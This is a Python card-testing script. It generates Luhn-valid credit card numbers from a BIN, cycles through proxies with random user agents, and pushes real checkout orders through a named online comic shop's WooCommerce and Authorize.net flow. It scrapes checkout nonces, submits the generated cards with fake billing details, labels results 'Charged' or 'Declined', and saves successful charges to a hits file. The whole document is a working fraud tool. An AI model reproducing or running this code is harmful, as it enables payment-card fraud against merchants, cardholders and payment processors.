import requests
import json
import html as html_parser
import re
import random
import time
import os
from bs4 import BeautifulSoup
from fake_useragent import UserAgent
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

TIMEOUT = 30
HITS_FILE = "charged.txt"

def save_hit(card, order_url):
    with open(HITS_FILE, "a") as f:
        f.write(f"{card} | {order_url}\n")

# ── Proxy loader ───────────────────────────────────────────
def load_proxies(path="proxies.txt"):
    if not os.path.exists(path):
        return []
    with open(path, "r") as f:
        lines = [l.strip() for l in f if l.strip()]
    proxies = []
    for line in lines:
        # Support: ip:port, user:pass@ip:port, http://...
        if not line.startswith("http"):
            line = "http://" + line
        proxies.append(line)
    return proxies

PROXIES = load_proxies()
_proxy_index = 0

def get_proxy():
    global _proxy_index
    if not PROXIES:
        return None
    proxy = PROXIES[_proxy_index % len(PROXIES)]
    _proxy_index += 1
    return {"http": proxy, "https": proxy}

def make_session(proxy=None):
    session = requests.Session()
    retry = Retry(total=2, backoff_factor=0.5, status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retry)
    session.mount('https://', adapter)
    session.mount('http://', adapter)
    if proxy:
        session.proxies.update(proxy)
    return session

def luhn_check(card_number):
    sum = 0
    num_digits = len(card_number)
    oddeven = num_digits & 1

    for count in range(0, num_digits):
        digit = int(card_number[count])
        if not ((count & 1) ^ oddeven):
            digit = digit * 2
        if digit > 9:
            digit = digit - 9
        sum = sum + digit

    return (sum % 10) == 0

def cc_gen(bin_format="484871xxxxxxxxxx"):
    out_cc = ""
    # Make sure bin_format is 16 chars (pad with x if needed)
    bin_format = (bin_format + "x" * 16)[:16]
    
    while True:
        cc = ""
        for x in range(15):
            if bin_format[x] in ("x", "X"):
                cc += str(random.randint(0,9))
            else:
                cc += bin_format[x]
        for i in range(10):
            check_cc = cc + str(i)
            if luhn_check(check_cc):
                out_cc = check_cc
                break
        if out_cc:
            break
            
    mm = str(random.randint(1,12)).zfill(2)
    yy = str(random.randint(25,32))
    cvv = str(random.randint(100,999))
    return f"{out_cc}|{mm}|{yy}|{cvv}"

def check_card(card):
    try:
        us = UserAgent()
        useragent = us.random

        cc, mm, yy, cvc = card.split("|")

        # Fresh session + optional proxy per card
        proxy = get_proxy()
        session = make_session(proxy)

        proxy_display = list(proxy.values())[0] if proxy else "No Proxy"
        print(f"Card  : {cc}|{mm}|{yy}|{cvc}")
        print(f"Proxy : {proxy_display}")
        
        headers = {
            'authority': 'backpackcomics.com',
            'accept': '*/*',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://backpackcomics.com',
            'referer': 'https://backpackcomics.com/product/large-3-inch-character-buttons-2/?removed_item=1',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': useragent,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'quantity': '1',
            'action': 'woodmart_ajax_add_to_cart',
            'add-to-cart': '11077',
        }
        
        add = session.post('https://backpackcomics.com/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=TIMEOUT)

        try:
            cart_json = add.json()
        except Exception:
            print(f"Status   : Error ⚠️")
            print(f"Response : Cart request returned invalid JSON / Site blocked")
            print("-" * 50)
            return

        carthash = cart_json.get("cart_hash")
        
        cookies = {
            'woocommerce_cart_hash': carthash,
        }
        
        headers.update({
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        })
        if 'content-type' in headers:
            del headers['content-type']
        if 'x-requested-with' in headers:
            del headers['x-requested-with']
            
        Checkout = session.get('https://backpackcomics.com/checkout/', headers=headers, cookies=cookies, timeout=TIMEOUT)
        
        html = Checkout.text
        
        update_order_review_nonce = None
        patterns = [
            r'update_order_review_nonce"\s*:\s*"([^"]+)"',
            r"update_order_review_nonce'\s*:\s*'([^']+)'",
            r'update_order_review_nonce\s*=\s*"([^"]+)"',
            r"update_order_review_nonce\s*=\s*'([^']+)'",
            r'update_order_review_nonce\s*:\s*([^,\s}]+)'
        ]
        
        for pat in patterns:
            match = re.search(pat, html)
            if match:
                update_order_review_nonce = match.group(1)
                break
                
        soup = BeautifulSoup(html, "html.parser")
        checkout_nonce = None
        
        checkout_input = soup.find("input", {"name": "woocommerce-process-checkout-nonce"})
        if checkout_input and checkout_input.has_attr("value"):
            checkout_nonce = checkout_input["value"]
            
        if not checkout_nonce:
            checkout_id = soup.find(id="woocommerce-process-checkout-nonce")
            if checkout_id and checkout_id.has_attr("value"):
                checkout_nonce = checkout_id["value"]
                
        # nonces extracted silently — no print
        
        cookies = {
            'woocommerce_items_in_cart': '1',
            'woocommerce_cart_hash': carthash,
        }
        
        headers = {
            'authority': 'backpackcomics.com',
            'accept': '*/*',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://backpackcomics.com',
            'referer': 'https://backpackcomics.com/checkout/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': useragent,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        params = {
            'wc-ajax': 'update_order_review',
        }
        
        data = f'security={update_order_review_nonce}&payment_method=authnet&country=US&state=NY&postcode=10080&city=New+York&address=123+Main+Street&address_2=&s_country=US&s_state=NY&s_postcode=10080&s_city=New+York&s_address=123+Main+Street&s_address_2=&has_full_address=true&post_data=wc_order_attribution_source_type%3Dtypein%26wc_order_attribution_referrer%3Dhttps%253A%252F%252Fbackpackcomics.com%252Fproduct%252Flarge-3-inch-character-buttons-2%252F%253Fremoved_item%253D1%26wc_order_attribution_utm_campaign%3D(none)%26wc_order_attribution_utm_source%3D(direct)%26wc_order_attribution_utm_medium%3D(none)%26wc_order_attribution_utm_content%3D(none)%26wc_order_attribution_utm_id%3D(none)%26wc_order_attribution_utm_term%3D(none)%26wc_order_attribution_utm_source_platform%3D(none)%26wc_order_attribution_utm_creative_format%3D(none)%26wc_order_attribution_utm_marketing_tactic%3D(none)%26wc_order_attribution_session_entry%3Dhttps%253A%252F%252Fbackpackcomics.com%252Fcheckout%252F%26wc_order_attribution_session_start_time%3D2025-12-26%252012%253A58%253A32%26wc_order_attribution_session_pages%3D1%26wc_order_attribution_session_count%3D1%26wc_order_attribution_user_agent%3D{requests.utils.quote(useragent)}%26billing_first_name%3DMarco%26billing_last_name%3DWillams%26billing_company%3DWillams%26billing_country%3DUS%26billing_address_1%3D123%2520Main%2520Street%26billing_address_2%3D%26billing_city%3DNew%2520York%26billing_state%3DNY%26billing_postcode%3D10080%26billing_phone%3D16023147676%26billing_email%3Dtaisirxshaikv2%2540gmail.com%26shipping_first_name%3DMarco%26shipping_last_name%3DWillams%26shipping_company%3DWillams%26shipping_country%3DUS%26shipping_address_1%3D123%2520Main%2520Street%26shipping_address_2%3D%26shipping_city%3DNew%2520York%26shipping_state%3DNY%26shipping_postcode%3D10080%26shipping_phone%3D16023147676%26order_comments%3D%26shipping_method%255B0%255D%3Dflat_rate%253A1%26payment_method%3Dauthnet%26authnet-card-number%3D%26authnet-card-expiry%3D%26authnet-card-cvc%3D%26woocommerce-process-checkout-nonce%3D{checkout_nonce}%26_wp_http_referer%3D%252Fcheckout%252F&shipping_method%5B0%5D=flat_rate%3A1'
        
        response = session.post('https://backpackcomics.com/', params=params, cookies=cookies, headers=headers, data=data, timeout=TIMEOUT)
        
        headers = {
            'authority': 'backpackcomics.com',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://backpackcomics.com',
            'referer': 'https://backpackcomics.com/checkout/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': useragent,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        params = {
            'wc-ajax': 'checkout',
        }
        
        data = f'wc_order_attribution_source_type=typein&wc_order_attribution_referrer=https%3A%2F%2Fbackpackcomics.com%2Fproduct%2Flarge-3-inch-character-buttons-2%2F%3Fremoved_item%3D1&wc_order_attribution_utm_campaign=(none)&wc_order_attribution_utm_source=(direct)&wc_order_attribution_utm_medium=(none)&wc_order_attribution_utm_content=(none)&wc_order_attribution_utm_id=(none)&wc_order_attribution_utm_term=(none)&wc_order_attribution_utm_source_platform=(none)&wc_order_attribution_utm_creative_format=(none)&wc_order_attribution_utm_marketing_tactic=(none)&wc_order_attribution_session_entry=https%3A%2F%2Fbackpackcomics.com%2Fcheckout%2F&wc_order_attribution_session_start_time=2025-12-26+12%3A58%3A32&wc_order_attribution_session_pages=1&wc_order_attribution_session_count=1&wc_order_attribution_user_agent={requests.utils.quote(useragent)}&billing_first_name=Marco&billing_last_name=Willams&billing_company=Willams&billing_country=US&billing_address_1=123+Main+Street&billing_address_2=&billing_city=New+York&billing_state=NY&billing_postcode=10080&billing_phone=16023147676&billing_email=taisirxshaikv2%40gmail.com&shipping_first_name=Marco&shipping_last_name=Willams&shipping_company=Willams&shipping_country=US&shipping_address_1=123+Main+Street&shipping_address_2=&shipping_city=New+York&shipping_state=NY&shipping_postcode=10080&shipping_phone=16023147676&order_comments=&shipping_method%5B0%5D=flat_rate%3A1&payment_method=authnet&authnet-card-number={cc}&authnet-card-expiry={mm}+%2F+{yy}&authnet-card-cvc={cvc}&woocommerce-process-checkout-nonce={checkout_nonce}&_wp_http_referer=%2F%3Fwc-ajax%3Dupdate_order_review'
        
        final = session.post('https://backpackcomics.com/', params=params, headers=headers, data=data, timeout=TIMEOUT)
        
        try:
            api_response = final.json()
        except Exception:
            print(f"Status   : Error ⚠️")
            print(f"Response : Invalid JSON / Site blocked")
            print("-" * 50)
            return

        result    = api_response.get("result", "").lower()
        redirect  = api_response.get("redirect", "")
        raw_msg   = api_response.get("messages", "")

        # ── clean HTML helper ──────────────────────────────
        def strip_html(s):
            s = re.sub(r"<!--.*?-->", "", s, flags=re.DOTALL)
            s = re.sub(r"<.*?>", "", s)
            s = html_parser.unescape(s)
            s = re.sub(r"\s+", " ", s).strip()
            return s

        clean_msg = strip_html(raw_msg) if isinstance(raw_msg, str) else ""

        # ── classify ───────────────────────────────────────
        status   = "Unknown ❓"
        response = clean_msg or "No message"

        if result == "success" and redirect and "order-received" in redirect:
            # Extract order ID from redirect URL
            order_id_match = re.search(r"order-received/(\d+)/", redirect)
            order_id = order_id_match.group(1) if order_id_match else "?"
            status   = "Charged 💎"
            response = f"Order #{order_id} | {redirect}"
            save_hit(card, redirect)

        elif result == "success":
            # success but no valid redirect → sandbox / block / fake pass
            status   = "CCN ✅"
            response = f"Live but no order redirect | redirect={redirect!r}"

        elif result == "failure":
            # Parse specific decline reason
            status = "Declined ❌"
            patterns_dec = [
                r"(The card was declined[^\.]*)",
                r"(Do Not Honor[^\.]*)",
                r"(Insufficient funds[^\.]*)",
                r"(Invalid card number[^\.]*)",
                r"(Expired card[^\.]*)",
                r"(The credit card number is invalid[^\.]*)",
                r"(Transaction cannot be accepted[^\.]*)",
                r"(Card declined[^\.]*)",
                r"Gateway Error:\s*([^\n\.]+)",
            ]
            for pat in patterns_dec:
                m = re.search(pat, clean_msg, re.IGNORECASE)
                if m:
                    response = m.group(1).strip()
                    break
            else:
                response = clean_msg[:120] if clean_msg else "Payment Failed"

        print(f"Status   : {status}")
        print(f"Response : {response}")
        print("-" * 50)
        return status

    except KeyboardInterrupt:
        raise
    except Exception as e:
        print(f"Status   : Error ⚠️")
        print(f"Response : {str(e)}")
        print("-" * 50)
        return "error"

if __name__ == "__main__":
    stats = {"charged": 0, "ccn": 0, "declined": 0, "error": 0, "total": 0}

    print("Welcome to Gen + Check Loop")
    print(f"Proxies loaded : {len(PROXIES)} ({'active' if PROXIES else 'none — running without proxy'})")
    print(f"Hits saved to  : {HITS_FILE}")
    bin_input = input("Enter BIN (e.g. 484871xxxxxxxxxx or just 484871, default is 484871): ").strip()
    if not bin_input:
        bin_input = "484871"

    print(f"\nStarting Loop with BIN: {bin_input}\n" + "="*50)

    while True:
        try:
            new_card = cc_gen(bin_input)
            result_status = check_card(new_card)
            stats["total"] += 1
            if result_status and "Charged" in result_status:
                stats["charged"] += 1
            elif result_status and "CCN" in result_status:
                stats["ccn"] += 1
            elif result_status and "Declined" in result_status:
                stats["declined"] += 1
            elif result_status == "error":
                stats["error"] += 1
            time.sleep(1)
        except KeyboardInterrupt:
            print("\n" + "="*50)
            print(f"Loop stopped. Summary:")
            print(f"  Total   : {stats['total']}")
            print(f"  Charged : {stats['charged']} 💎")
            print(f"  CCN     : {stats['ccn']} ✅")
            print(f"  Declined: {stats['declined']} ❌")
            print(f"  Errors  : {stats['error']} ⚠️")
            print("="*50)
            break
        except Exception as e:
            stats["error"] += 1
            print(f"Error in main loop: {e}")
            time.sleep(2)